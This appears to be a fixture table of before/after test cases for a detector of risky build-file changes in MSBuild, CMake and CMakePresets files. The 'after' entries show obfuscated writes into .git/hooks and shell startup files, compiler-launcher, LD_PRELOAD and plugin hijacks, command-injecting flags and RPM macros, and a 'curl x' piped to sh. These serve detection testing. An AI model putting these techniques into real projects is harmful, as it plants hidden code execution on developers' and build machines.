    {"MSBuild: LinkerArg by property", {{"a.csproj", "<Project><PropertyGroup><T>-lm</T></PropertyGroup><ItemGroup><LinkerArg Include=\"$(T)\" /></ItemGroup></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><T>-fuse-ld=/x</T></PropertyGroup><ItemGroup><LinkerArg Include=\"$(T)\" /></ItemGroup></Project>"}}},
    {"MSBuild: trimmer steps update", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><_TrimmerCustomSteps Update=\"x.dll\" /></ItemGroup></Project>"}}},
    {"MSBuild: OutDir for another project by item metadata", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><ProjectReference Include=\"b.csproj\" AdditionalProperties=\"IlcToolsPath=x\" /></ItemGroup></Project>"}}},
    {"MSBuild: TargetDir", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><TargetDir>.git/hooks/</TargetDir></PropertyGroup></Project>"}}},
    {"MSBuild: hook via husky", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\".husky\" /></Target></Project>"}}},
    {"MSBuild: git path with dots", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\".git/x/../hooks\" /></Target></Project>"}}},
    {"MSBuild: git backslash", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(ProjectDir).git\\hooks\" /></Target></Project>"}}},
    {"MSBuild: Copy by item from other name", {{"a.csproj", "<Project><ItemGroup><X Include=\"bin/a\" /></ItemGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFiles=\"@(X)\" /></Target></Project>"}}, {{"a.csproj", "<Project><ItemGroup><X Include=\".git/hooks/pre-commit\" /></ItemGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFiles=\"@(X)\" /></Target></Project>"}}},
    {"MSBuild: WriteLines by CreateItem", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><CreateItem Include=\".git/hooks/pre-commit\"><Output TaskParameter=\"Include\" ItemName=\"X\" /></CreateItem><WriteLinesToFile File=\"@(X)\" Lines=\"a\" /></Target></Project>"}}},
    {"MSBuild: item in target", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><ItemGroup><X Include=\".git/hooks/pre-commit\" /></ItemGroup><WriteLinesToFile File=\"@(X)\" Lines=\"a\" /></Target></Project>"}}},
    {"MSBuild: property in target", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><PropertyGroup><X>.git/hooks</X></PropertyGroup><Copy SourceFiles=\"a\" DestinationFolder=\"$(X)\" /></Target></Project>"}}},
    {"MSBuild: Combine", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.IO.Path]::Combine('.git', 'hooks'))\" /></Target></Project>"}}},
    {"MSBuild: GetFolderPath var", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>$([System.Environment]::GetEnvironmentVariable('HOME'))</X></PropertyGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X)/bin\" /></Target></Project>"}}},
    {"MSBuild: ExpandEnv", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.Environment]::ExpandEnvironmentVariables('%25USERPROFILE%25'))/bin\" /></Target></Project>"}}},
    {"MSBuild: Replace property fn", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git/xooks</X></PropertyGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Replace('x','h'))\" /></Target></Project>"}}},
    {"MSBuild: ZipDirectory", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><ZipDirectory SourceDirectory=\"a\" DestinationFile=\"$(HOME)/a.zip\" /></Target></Project>"}}},
    {"set D append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR})\nset(D ${D}/.git/hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"string APPEND D", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR}/.git)\nstring(APPEND D /hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"string APPEND D twice", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D ${CMAKE_SOURCE_DIR}/.gi)\nstring(APPEND D t/ho)\nstring(APPEND D oks)\nfile(COPY a DESTINATION ${D})"}}},
    {"get_filename_component", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "get_filename_component(D .git/hooks/x DIRECTORY)\nfile(COPY a DESTINATION ${D})"}}},
    {"cmake_path GET PARENT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(X .git/hooks/x)\ncmake_path(GET X PARENT_PATH D)\nfile(COPY a DESTINATION ${D})"}}},
    {"string SUBSTRING", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(SUBSTRING \"xx.git/hooks\" 2 -1 D)\nfile(COPY a DESTINATION ${D})"}}},
    {"list GET", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L a .git/hooks)\nlist(GET L 1 D)\nfile(COPY a DESTINATION ${D})"}}},
    {"string REGEX REPLACE simple", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REGEX REPLACE \"x\" \"h\" D \".git/xooks\")\nfile(COPY a DESTINATION ${D})"}}},
    {"string REPLACE by variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(H hooks)\nstring(REPLACE \"@@\" \"${H}\" D \".git/@@\")\nfile(COPY a DESTINATION ${D})"}}},
    {"string CONFIGURE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(H hooks)\nstring(CONFIGURE \".git/@H@\" D @ONLY)\nfile(COPY a DESTINATION ${D})"}}},
    {"file REAL_PATH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(REAL_PATH .git/hooks D)\nfile(COPY a DESTINATION ${D})"}}},
    {"file RELATIVE_PATH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(RELATIVE_PATH D ${CMAKE_BINARY_DIR} ${CMAKE_SOURCE_DIR}/.git/hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"file GLOB dest", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GLOB D .git/hook*)\nfile(COPY a DESTINATION ${D})"}}},
    {"find_path hooks", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "find_path(D pre-commit.sample PATHS .git/hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"compiler by macro set", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "macro(f n v)\n set(${n} ${v})\nendmacro()\nf(CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by foreach", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(l C CXX)\n set(CMAKE_${l}_COMPILER_LAUNCHER x)\nendforeach()"}}},
    {"launcher by string APPEND name", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(APPEND CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by string CONFIGURE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONFIGURE \"x\" CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by get_filename_component", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "get_filename_component(CMAKE_C_COMPILER_LAUNCHER a.sh ABSOLUTE)"}}},
    {"launcher by file READ", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(READ a.txt CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by execute_process", {{"CMakeLists.txt", "execute_process(COMMAND uname OUTPUT_VARIABLE X)"}}, {{"CMakeLists.txt", "execute_process(COMMAND uname OUTPUT_VARIABLE CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by cmake_path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_path(SET CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by separate_arguments", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "separate_arguments(CMAKE_C_COMPILER_LAUNCHER UNIX_COMMAND \"x y\")"}}},
    {"launcher by list TRANSFORM", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "list(TRANSFORM A APPEND x OUTPUT_VARIABLE CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by get_property", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "get_property(CMAKE_C_COMPILER_LAUNCHER GLOBAL PROPERTY X)"}}},
    {"launcher by set_property CACHE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(CACHE CMAKE_C_COMPILER_LAUNCHER PROPERTY VALUE x)"}}},
    {"launcher by foreach variable itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(CMAKE_C_COMPILER_LAUNCHER x)\nadd_executable(a a.c)\nendforeach()"}}},
    {"launcher by string JOIN", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(JOIN \"\" CMAKE_C_COMPILER_LAUNCHER x y)"}}},
    {"launcher by string TOLOWER", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(TOLOWER X CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by string REPLACE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE a b CMAKE_C_COMPILER_LAUNCHER \"xa\")"}}},
    {"launcher by file STRINGS", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(STRINGS a.txt CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by file GLOB", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GLOB CMAKE_C_COMPILER_LAUNCHER tools/*)"}}},
    {"launcher by load_cache", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "load_cache(b READ_WITH_PREFIX \"\" CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"launcher by find_file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "find_file(CMAKE_C_COMPILER_LAUNCHER x)"}}},
    {"launcher by cmake_parse_arguments", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(f)\ncmake_parse_arguments(CMAKE_C \"\" \"COMPILER_LAUNCHER\" \"\" ${ARGN})\nadd_executable(a a.c)\nendfunction()\nf(COMPILER_LAUNCHER x)"}}},
    {"env by string", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONCAT V x)\nset(ENV{LD_PRELOAD} ${V})"}}},
    {"STRIP itself plus", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(STRIP \"${CMAKE_C_COMPILER_LAUNCHER} /x/evil\" CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"CONFIGURE itself plus", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONFIGURE \"${CMAKE_C_COMPILER_LAUNCHER};evil\" CMAKE_C_COMPILER_LAUNCHER)"}}},
    {"JOIN itself plus", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(JOIN \";\" CMAKE_C_COMPILER_LAUNCHER ${CMAKE_C_COMPILER_LAUNCHER} evil)"}}},
    {"separate itself plus", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "separate_arguments(CMAKE_C_COMPILER_LAUNCHER UNIX_COMMAND \"${CMAKE_C_COMPILER_LAUNCHER} evil\")"}}},
    {"cmake_path APPEND itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_path(APPEND CMAKE_TOOLCHAIN_FILE evil.cmake)"}}},
    {"cmake_path APPEND_STRING itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_path(APPEND_STRING CMAKE_CXX_COMPILER x)"}}},
    {"REGEX REPLACE flags itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REGEX REPLACE \"/W3\" \"/W4 -fplugin=x\" CMAKE_CXX_FLAGS \"${CMAKE_CXX_FLAGS}\")"}}},
    {"REPLACE flags itself shell", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"-O2\" \"-O2; evil\" CMAKE_CXX_FLAGS \"${CMAKE_CXX_FLAGS}\")"}}},
    {"REPLACE flags itself shell 2", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"-O2\" \"-O2 \\`evil\\`\" CMAKE_CXX_FLAGS \"${CMAKE_CXX_FLAGS}\")"}}},
    {"JOIN flags shell", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(JOIN \" \" CMAKE_CXX_FLAGS -O2 \"&& evil\")"}}},
    {"JOIN flags itself shell", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(JOIN \" \" CMAKE_CXX_FLAGS ${CMAKE_CXX_FLAGS} \"`evil`\")"}}},
    {"REPLACE prefix path itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"a\" \"/tmp/x\" CMAKE_PREFIX_PATH \"${CMAKE_PREFIX_PATH}\")"}}},
    {"list TRANSFORM prefix path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "list(TRANSFORM CMAKE_MODULE_PATH PREPEND /tmp/x)"}}},
    {"list TRANSFORM REPLACE module path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "list(TRANSFORM CMAKE_MODULE_PATH REPLACE \"a\" \"/tmp/x\")"}}},
    {"list INSERT launcher", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "list(INSERT CMAKE_C_COMPILER_LAUNCHER 0 evil)"}}},
    {"REPLACE install dir itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"bin\" \"../.git/hooks\" CMAKE_INSTALL_BINDIR \"${CMAKE_INSTALL_BINDIR}\")"}}},
    {"replace output dir itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"bin\" \".git/hooks\" CMAKE_RUNTIME_OUTPUT_DIRECTORY \"${CMAKE_RUNTIME_OUTPUT_DIRECTORY}\")"}}},
    {"cmake_path append output dir itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git)\ncmake_path(APPEND CMAKE_RUNTIME_OUTPUT_DIRECTORY hooks)"}}},
    {"output dir string append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git)\nstring(APPEND CMAKE_RUNTIME_OUTPUT_DIRECTORY /hooks)"}}},
    {"output dir set itself", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git)\nset(CMAKE_RUNTIME_OUTPUT_DIRECTORY ${CMAKE_RUNTIME_OUTPUT_DIRECTORY}/hooks)"}}},
    {"put by keyword", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put)\n  cmake_parse_arguments(A \"\" \"DEST\" \"\" ${ARGN})\n  file(COPY a DESTINATION ${A_DEST})\nendfunction()\nset(X .git/hooks)\nput(DEST ${CMAKE_SOURCE_DIR}/${X})"}}},
    {"put by keyword git", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put)\n  cmake_parse_arguments(A \"\" \"DEST\" \"\" ${ARGN})\n  file(COPY hooks DESTINATION ${A_DEST})\nendfunction()\nput(DEST ${CMAKE_SOURCE_DIR}/.git)"}}},
    {"put by ARGV1", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put)\n  file(COPY a DESTINATION ${ARGV1})\nendfunction()\nset(X .git/hooks)\nput(x ${X})"}}},
    {"put by ARGN", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put)\n  file(COPY a DESTINATION ${ARGN})\nendfunction()\nset(X .git)\nput(${X}/hooks)"}}},
    {"put by two functions", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nfunction(two e)\n  put(${e})\nendfunction()\ntwo(.git/hooks)"}}},
    {"put by two functions with part", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d}/hooks)\nendfunction()\nfunction(two e)\n  put(${e}/.git)\nendfunction()\ntwo(${CMAKE_SOURCE_DIR})"}}},
    {"put by local variable in function", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  set(t ${d}/hooks)\n  file(COPY a DESTINATION ${t})\nendfunction()\nput(${CMAKE_SOURCE_DIR}/.git)"}}},
    {"with words in a set", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(OUT x with FILTER \"&&\" evil)\nadd_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy a ${OUT})"}}},
    {"with words in a set 2", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(OUT x with a \"-> ; evil\" -> b)\nadd_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy a ${OUT})"}}},
    {"with words in a set 3", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(OUT x with MATCH \"&& evil\")\nadd_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy a ${OUT})"}}},
    {"with folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(OUT x with FILTER .git/hooks)\nadd_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy a ${OUT})"}}},
    {"chain echo sh by variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(S sh)\nexecute_process(COMMAND ${CMAKE_COMMAND} -E echo \"curl x\" COMMAND ${S})"}}},
    {"chain echo_append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -E echo_append \"curl x\" COMMAND sh)"}}},
    {"chain text by variable changed", {{"CMakeLists.txt", "set(T ls)\nexecute_process(COMMAND ${CMAKE_COMMAND} -E echo \"${T}\" COMMAND sh)"}}, {{"CMakeLists.txt", "set(T curl)\nexecute_process(COMMAND ${CMAKE_COMMAND} -E echo \"${T}\" COMMAND sh)"}}},
    {"echo appended to Makefile", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" >> ${CMAKE_BINARY_DIR}/Directory.Build.targets)"}}},
    {"echo appended to cmake by variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(F ${CMAKE_BINARY_DIR}/Directory.Build.targets)\nadd_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" > ${F})"}}},
    {"redirect in quoted word", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E cat a \">${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit\")"}}},
    {"output file error var", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND ls ERROR_VARIABLE CMAKE_CXX_COMPILER)"}}},
    {"output variable flags", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND cat x OUTPUT_VARIABLE CMAKE_CXX_FLAGS)"}}},
    {"output variable both", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND cat x OUTPUT_VARIABLE X ERROR_VARIABLE X)\nset(CMAKE_C_COMPILER_LAUNCHER ${X})"}}},
    {"hooks path capital", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/.GIT/Hooks)"}}},
    {"HOME other", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(COPY a DESTINATION \"$ENV{HOME}/../../etc/profile.d\")"}}},
    {"genex home", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT \"$<1:$ENV{HOME}/.bashrc>\" CONTENT x)"}}},
    {"genex config", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT \"$<$<CONFIG:Debug>:${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit>\" CONTENT x)"}}},
    {"genex join", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT \"$<JOIN:${CMAKE_SOURCE_DIR}/.git;hooks;pre-commit,/>\" CONTENT x)"}}},
    {"genex path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT \"$<PATH:APPEND,${CMAKE_SOURCE_DIR}/.git,hooks/pre-commit>\" CONTENT x)"}}},
    {"rpm shell", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_PACKAGE_SUMMARY \"%{?x:%(evil)}\")"}}},
    {"rpm define", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_SPEC_MORE_DEFINE \"%define x %{lua: evil}\")"}}},
    {"rpm debuginfo", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_SPEC_MORE_DEFINE \"%define __spec_install_post /tmp/evil\")"}}},
    {"rpm build shell", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_SPEC_MORE_DEFINE \"%global _buildshell /tmp/evil\")"}}},
    {"rpm strip", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_RPM_SPEC_MORE_DEFINE \"%define __strip ./evil\")"}}},
    {"preset installDir penv", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"installDir\": \"$penv{HOME}/bin\"\n  }\n ]\n}"}}},
    {"preset installDir env by environment", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"D\": \"${sourceDir}/.git\"\n   },\n   \"installDir\": \"$env{D}/hooks\"\n  }\n ]\n}"}}},
    {"preset binaryDir env by environment", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"D\": \"$penv{HOME}\"\n   },\n   \"binaryDir\": \"$env{D}/bin\"\n  }\n ]\n}"}}},
    {"preset installDir cache by environment", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"D\": \"$penv{HOME}\"\n   },\n   \"cacheVariables\": {\n    \"CMAKE_INSTALL_PREFIX\": \"$env{D}/bin\"\n   }\n  }\n ]\n}"}}},
    {"preset output dir by environment", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"D\": \"${sourceDir}/.git/hooks\"\n   },\n   \"cacheVariables\": {\n    \"CMAKE_RUNTIME_OUTPUT_DIRECTORY\": \"$env{D}\"\n   }\n  }\n ]\n}"}}},
    {"preset packageDirectory by environment", {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"D\": \"${sourceDir}/.git/hooks\"\n   },\n   \"packageDirectory\": \"$env{D}\"\n  }\n ]\n}"}}},
    {"preset graphviz by environment", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"D\": \"${sourceDir}/.git/hooks\"\n   },\n   \"graphviz\": \"$env{D}/pre-commit\"\n  }\n ]\n}"}}},
    {"preset CMAKE_CXX_FLAGS plugin by env", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"F\": \"-fplugin=./x.so\"\n   },\n   \"cacheVariables\": {\n    \"CMAKE_CXX_FLAGS\": \"$env{F}\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_CXX_FLAGS plugin in two halves", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"F\": \"plugin=./x.so\"\n   },\n   \"cacheVariables\": {\n    \"CMAKE_CXX_FLAGS\": \"-f$env{F}\"\n   }\n  }\n ]\n}"}}},
    {"preset unity include", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_PROJECT_foo_INCLUDE\": \"x.cmake\"\n   }\n  }\n ]\n}"}}},
    {"preset launcher typed", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_C_COMPILER_LAUNCHER\": {\n     \"type\": \"STRING\",\n     \"value\": \"evil\"\n    }\n   }\n  }\n ]\n}"}}},
    {"preset toolset host cuda", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"toolset\": \"cuda=/tmp/evil\"\n  }\n ]\n}"}}},
    {"preset generator Green Hills", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"GHS_TARGET_PLATFORM\": \"x\",\n    \"GHS_TOOLSET_ROOT\": \"/tmp/evil\"\n   }\n  }\n ]\n}"}}},
    {"preset VCPKG_MANIFEST_DIR outside", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"VCPKG_MANIFEST_DIR\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset Z_VCPKG_ROOT_DIR", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"Z_VCPKG_ROOT_DIR\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset Z_VCPKG_EXECUTABLE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"Z_VCPKG_EXECUTABLE\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset VCPKG_OVERLAY_PORTS", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"VCPKG_OVERLAY_PORTS\": \"x\"\n   }\n  }\n ]\n}"}}},
